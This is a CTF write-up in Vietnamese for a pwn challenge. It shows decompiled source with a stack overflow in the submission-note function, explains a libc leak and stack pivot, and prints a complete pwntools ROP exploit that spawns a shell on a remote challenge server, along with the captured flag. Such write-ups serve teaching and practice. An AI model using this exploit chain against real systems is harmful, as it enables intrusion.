# Tran bo dem
## Source code
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int result; // eax
  int choice; // [rsp+Ch] [rbp-4h] BYREF

  setvbuf(stdin, 0, 2, 0);
  setvbuf(_bss_start, 0, 2, 0);
  while ( 2 )
  {
    show_menu();
    if ( (unsigned int)__isoc99_scanf("%d", &choice) != 1 )
      return 0;
    switch ( choice )
    {
      case 1:
        register_candidate();
        continue;
      case 2:
        import_review();
        continue;
      case 3:
        show_summary();
        continue;
      case 4:
        submit_application();
        continue;
      case 5:
        say("Goodbye.\n");
        result = 0;
        break;
      default:
        say("Unknown option.\n");
        continue;
    }
    break;
  }
  return result;
}
void __cdecl register_candidate()
{
  int track; // [rsp+Ch] [rbp-4h] BYREF

  say("Full name> ");
  if ( (unsigned int)__isoc99_scanf(" %63[^\n]", &candidate_0) == 1 )
  {
    say("Student ID> ");
    if ( (unsigned int)__isoc99_scanf("%31s", candidate_0.student_id) == 1 )
    {
      say("Track (1=Web, 2=Pwn, 3=Reverse, 4=Crypto)> ");
      if ( (unsigned int)__isoc99_scanf("%d", &track) == 1 )
      {
        if ( track > 0 && track <= 4 )
        {
          candidate_0.track = track;
          candidate_0.registered = 1;
          say("Candidate registered successfully.\n");
        }
        else
        {
          say("Unknown track; registration cancelled.\n");
        }
      }
    }
  }
}
void __cdecl import_review()
{
  if ( require_registration() )
  {
    say("Raw review batch> ");
    read_exact(review_records, 0x200u);
    say("Review batch imported.\n");
  }
}
void __cdecl show_summary()
{
  const char *v0; // rax
  const char *v1; // rax
  uint64_t record; // [rsp+10h] [rbp-20h]
  unsigned int i; // [rsp+1Ch] [rbp-14h]
  unsigned int total; // [rsp+20h] [rbp-10h]
  unsigned int recommended; // [rsp+24h] [rbp-Ch]
  unsigned int valid_scores; // [rsp+28h] [rbp-8h]
  unsigned int imported; // [rsp+2Ch] [rbp-4h]

  imported = 0;
  valid_scores = 0;
  recommended = 0;
  total = 0;
  if ( require_registration() )
  {
    printf("\nCandidate : %s\n", candidate_0.name);
    printf("Student ID: %s\n", candidate_0.student_id);
    v0 = track_name(candidate_0.track);
    printf("Track     : %s\n", v0);
    for ( i = 0; i <= 0x3F; ++i )
    {
      record = review_records[i];
      if ( record )
      {
        ++imported;
        if ( (unsigned __int8)record <= 0x64u )
        {
          ++valid_scores;
          total += (unsigned __int8)record;
        }
        if ( (record & 0x100) != 0 )
          ++recommended;
      }
    }
    printf("Reviews   : %u imported, %u valid scores\n", imported, valid_scores);
    if ( valid_scores )
    {
      printf("Average   : %u/100\n", total / valid_scores);
      if ( total / valid_scores > 0x4F && recommended )
        v1 = "shortlisted for interview";
      else
        v1 = "needs further review";
      printf("Status    : %s\n", v1);
    }
    else
    {
      printf("Status    : waiting for valid reviews\n");
    }
  }
}
void __cdecl submit_application()
{
  char note[64]; // [rsp+0h] [rbp-50h] BYREF
  int c; // [rsp+4Ch] [rbp-4h]

  if ( require_registration() )
  {
    if ( submission_used )
    {
      say("Application already submitted.\n");
    }
    else
    {
      submission_used = 1;
      say("Submission note> ");
      do
        c = getchar();
      while ( c != 10 && c != -1 );
      read(0, note, 0x80u);
      say("Application submitted for review.\n");
    }
  }
}
```
Code của bài này khá dễ đọc và rõ ràng
## Bug
Ta có buffer overflow khá rõ ở đây 

<img width="936" height="762" alt="image" src="https://github.com/user-attachments/assets/c30cb794-0c2f-414d-8ead-84d3cb63e8c7" />


## How to solve
Tuy code của bài khá rõ nhưng hướng giải lại khá bí khi ta có thể đè qua saved rip nhưng lúc này chưa leak được gì. Nhưng nếu chịu khó đi tìm thì sẽ thấy trong đống gadget của bài có `pop rdi`.

<img width="563" height="65" alt="image" src="https://github.com/user-attachments/assets/e737f2e8-9f1f-4ad5-8519-7299a5de16c2" />


Có `pop rdi` thì ta làm được gì chắc chắn là leak libc rồi. Ta chỉ cần set up đè saved rip bằng pop rdi rồi tiếp sau đó là một địa chỉ chứa libc bên trong và cho nó ret ngay vào call printf bên trong show_summary

<img width="711" height="77" alt="image" src="https://github.com/user-attachments/assets/49dd3a76-7f70-4ae2-a6dc-18b6256cfd57" />


<img width="850" height="109" alt="image" src="https://github.com/user-attachments/assets/a3939a35-1d33-4ce6-91c4-b9997878b109" />


Buộc phải nhảy thẳng vào lúc call vì mình đã set up rdi rồi nếu mà nhảy vô phía trên mà nó set up lại thanh ghi rdi thì mọi công sức coi như công cốc

Tuy nhiên sau khi leak libc xong thì chương trình sẽ dead vì mình đè padding vào saved rbp nên nếu nó tương tác với rbp là hỏng ngay. Vậy nên giờ ta phải chọn đè saved rbp thành một địa chỉ hợp lệ và nằm ở nơi có sẵn ropchain của mình ở đó

<img width="831" height="482" alt="image" src="https://github.com/user-attachments/assets/b6337079-f015-4655-ae94-4b925f14be24" />


Lí do chọn ở khoảng này là vì hàm `import_review` cho phép ta nhập dữ liệu vào đó vậy nên nếu ta set up sẵn rop ở đó rồi mới leak thì chương trình sẽ không dead nữa. Vậy giờ mình nhập cái gì vào chỗ đó
- Ta có lúc này stack frame đã ở binary rồi chứ không còn ở stack nữa nên ta set up saved rbp cho nó thành một địa chỉ thật cao để cho thực thi hàm nó trừ xuống thì cũng không lỗi. 
- Vì ta phải nhập cái chuỗi rop này vào trước khi  leak libc nên không có nhập ropchain để getshell vào được nên ta sẽ cho saved rip thành lệnh read ở hàm `submit` để ta có thể nhập ropchain get shell vào

<img width="1962" height="669" alt="image" src="https://github.com/user-attachments/assets/74a5eb05-9c9d-4a91-b269-8f075756b15b" />


Sau khi nhảy vào read thì giờ chỉ cần đè tới padding tới saved rip rồi nhập ropchain get shell vào thôi vì lúc này saved rbp đã khá cao rồi

<img width="1301" height="344" alt="image" src="https://github.com/user-attachments/assets/ea588a53-cfad-4a1a-9558-7bdd905a4c37" />

## Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./chall_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False) 
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('62.171.183.36', 30019)
else:
    p = process(exe.path)
# GDB()
# input()
###              Leak libc              ###
sla(b'choice> ',b'1')
sla(b'Full name> ',b'a'*63)
sla(b'Student ID> ',b'b'*31)
sla(b'Track (1=Web, 2=Pwn, 3=Reverse, 4=Crypto)> ',b'2')
sla(b'choice> ',b'2')
sa(b'Raw review batch> ',b'c'*384+p64(0x404800)+p64(0x4015d0)+b'd'*112)
sla(b'choice> ',b'3')
sla(b'choice> ',b'4')
sa(b'Submission note> ',b'a'*80+p64(0x404200)+p64(0x0000000000401186)+p64(0x404070)+p64(0x40142b))
ru(b'Application submitted for review.')
r(1)
libc_leak=u64(r(6)+b'\0'*2)
print('libc leak:',hex(libc_leak))
libc.address=libc_leak-0x2038e0
print('libc base:',hex(libc.address))
###           Get shell              ###
poprdi=0x0000000000401186
binsh=next(libc.search(b'/bin/sh'))
ret=0x00000000004016dc
system=libc.sym['system']
s(b'a'*80+p64(0x404808)+p64(poprdi)+p64(binsh)+p64(ret)+p64(system))
# KCSC{ret2dlresolve_is_the_intended_solve}
ia()

```
## Kinh nghiệm và bài học rút ra
Bài này khi giải ra rồi thì nhìn code solve ngắn thật nhưng để giải được nó là cả một quá trình khi phải tính toán làm sao để leak libc rồi tính toán sao để cho chương trình leak xong không dead và còn là nghệ thuật khi set up các thanh ghi cũng như saved rbp để control được và stack pivot
